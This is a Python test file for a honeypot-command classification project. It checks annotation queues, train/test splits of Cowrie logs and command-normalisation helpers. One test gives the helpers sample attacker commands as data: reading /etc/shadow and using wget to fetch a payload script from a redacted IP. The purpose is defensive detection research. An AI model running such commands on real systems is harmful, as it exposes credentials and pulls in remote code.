import csv
import json
import os
import subprocess
import sys
from collections import defaultdict
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from scripts.prepare_model_a_annotation import is_simple_common, normalize, sample_stratum

SPLITS = ROOT / "dataset/splits/cowrie_model_a_prep_v1"
FIXTURE_COMMANDS = ROOT / "tests/fixtures/cowrie/processed/cowrie_commands.jsonl"
FIXTURE_SPLITS = ROOT / "tests/fixtures/cowrie/splits"

_FULL_MODEL_A_FILES = (
    ROOT / "dataset/processed/cowrie/cowrie_commands.jsonl",
    SPLITS / "session_heldout.csv",
    SPLITS / "template_heldout.csv",
    SPLITS / "split_manifest.json",
)


def _has_full_model_a_corpus() -> bool:
    if os.environ.get("DECEPTRA_SKIP_CORPUS_TESTS") == "1":
        return False
    return all(path.is_file() for path in _FULL_MODEL_A_FILES)


FULL_MODEL_A_SKIP_REASON = (
    "External Cowrie Model A splits/commands unavailable at dataset/processed/cowrie/ and "
    "dataset/splits/cowrie_model_a_prep_v1/ (git-ignored local corpus; skipped cleanly on fresh checkouts)."
)


def _assert_splits_preserve_source(commands_jsonl: Path, splits_dir: Path, expected_count: int) -> None:
    source = {
        json.loads(line)["event_id"]: json.loads(line)["membership"]
        for line in commands_jsonl.open(encoding="utf-8")
    }
    for name in ("session_heldout", "template_heldout"):
        rows = list(csv.DictReader((splits_dir / f"{name}.csv").open(encoding="utf-8", newline="")))
        assert len(rows) == expected_count
        assert {r["record_id"] for r in rows} == set(source)
        assert all(source[r["record_id"]] == r["existing_membership"] for r in rows)


def _assert_experimental_split_invariants(splits_dir: Path, expected_crossing_templates: int) -> None:
    manifest = json.loads((splits_dir / "split_manifest.json").read_text(encoding="utf-8"))
    session_rows = csv.DictReader((splits_dir / "session_heldout.csv").open(encoding="utf-8", newline=""))
    session_membership = defaultdict(set)
    for row in session_rows:
        session_membership[row["session_id"]].add(row["experimental_membership"])
    assert sum(len(splits) > 1 for splits in session_membership.values()) == 0
    assert manifest["session_heldout"]["cross_session_violations"] == 0
    assert manifest["session_heldout"]["eligible_templates_crossing_splits"] == expected_crossing_templates

    template_rows = csv.DictReader((splits_dir / "template_heldout.csv").open(encoding="utf-8", newline=""))
    template_membership = defaultdict(set)
    session_membership = defaultdict(set)
    for row in template_rows:
        session_membership[row["session_id"]].add(row["experimental_membership"])
        if row["template_eval_eligible"] == "True":
            template_membership[row["template_group_id"]].add(row["experimental_membership"])
    assert sum(len(splits) > 1 for splits in session_membership.values()) == 0
    assert sum(len(splits) > 1 for splits in template_membership.values()) == 0
    assert manifest["template_heldout"]["eligible_template_split_violations"] == 0


# ---------------------------------------------------------------------------
# Core tests (always run from a fresh repository checkout)
# ---------------------------------------------------------------------------

def test_annotation_schema_and_queue_have_no_assigned_labels():
    schema = json.loads((ROOT / "dataset/classifier/label_schema.json").read_text(encoding="utf-8"))
    assert schema["dataset_scope"]["unknown_is_supervised_class"] is False
    assert schema["dataset_scope"]["default_threat_verdict"] == "UNKNOWN"
    queue = list(csv.DictReader((ROOT / "dataset/classifier/annotation_queue.csv").open(encoding="utf-8", newline="")))
    assert len(queue) == 209
    assert len({r["session_id"] for r in queue}) == len(queue)
    assert {r["current_threat_verdict"] for r in queue} == {"UNKNOWN"}
    assert {r["adjudication_status"] for r in queue} == {"PENDING"}
    assert all(r["annotator_threat_verdict"] == "" and r["annotator_threat_category"] == "" for r in queue)
    assert all(r["label_provenance"] == "NOT_ANNOTATED" for r in queue)
    assert all(isinstance(json.loads(r["context_before_json"]), list) for r in queue)
    assert all(isinstance(json.loads(r["context_after_json"]), list) for r in queue)


def test_fixture_new_splits_preserve_source_records_and_membership():
    _assert_splits_preserve_source(FIXTURE_COMMANDS, FIXTURE_SPLITS, expected_count=6)


def test_fixture_experimental_split_grouping_and_template_overlap_are_reported():
    _assert_experimental_split_invariants(FIXTURE_SPLITS, expected_crossing_templates=1)


def test_preparation_helpers_normalize_common_and_strata():
    assert normalize("  UNAME   -a  ") == "uname -a"
    assert is_simple_common("enable") is True
    assert is_simple_common("wget http://[REDACTED_IP]/payload.sh") is False
    assert sample_stratum("cat /etc/shadow") == "credential_access_signal"
    assert sample_stratum("wget http://[REDACTED_IP]/payload.sh") == "transfer_or_staging_signal"
    assert sample_stratum("uname -a") == "discovery_signal"


def test_preparation_script_refuses_overwrite_without_force():
    result = subprocess.run(
        [sys.executable, str(ROOT / "scripts/prepare_model_a_annotation.py")],
        cwd=ROOT, capture_output=True, text=True, check=False,
    )
    assert result.returncode != 0
    assert "--force" in result.stderr


# ---------------------------------------------------------------------------
# Optional full-corpus tests (require local Cowrie splits and processed commands)
# ---------------------------------------------------------------------------

@pytest.mark.cowrie_corpus
@pytest.mark.skipif(not _has_full_model_a_corpus(), reason=FULL_MODEL_A_SKIP_REASON)
def test_new_splits_preserve_source_records_and_membership():
    _assert_splits_preserve_source(
        ROOT / "dataset/processed/cowrie/cowrie_commands.jsonl",
        SPLITS,
        expected_count=199_673,
    )


@pytest.mark.cowrie_corpus
@pytest.mark.skipif(not _has_full_model_a_corpus(), reason=FULL_MODEL_A_SKIP_REASON)
def test_experimental_split_grouping_and_template_overlap_are_reported():
    _assert_experimental_split_invariants(SPLITS, expected_crossing_templates=288)


@pytest.mark.cowrie_corpus
@pytest.mark.skipif(not _has_full_model_a_corpus(), reason=FULL_MODEL_A_SKIP_REASON)
def test_split_analysis_records_399_overlaps_and_parameterized_cases():
    manifest = json.loads((SPLITS / "split_manifest.json").read_text(encoding="utf-8"))
    x = manifest["shared_split_command_analysis"]
    assert x["normalized_command_strings_shared_across_existing_splits"] == 399
    assert x["records_in_shared_strings"] == 147_528
    assert x["raw_ip_variant_audit"]["groups_with_raw_ip_parameter_variants"] == 12
    report = (ROOT / "reports/DECEPTRA_MODEL_A_SPLIT_ANALYSIS.md").read_text(encoding="utf-8")
    assert "399 distinct command strings" in report
    assert "12 groups" in report
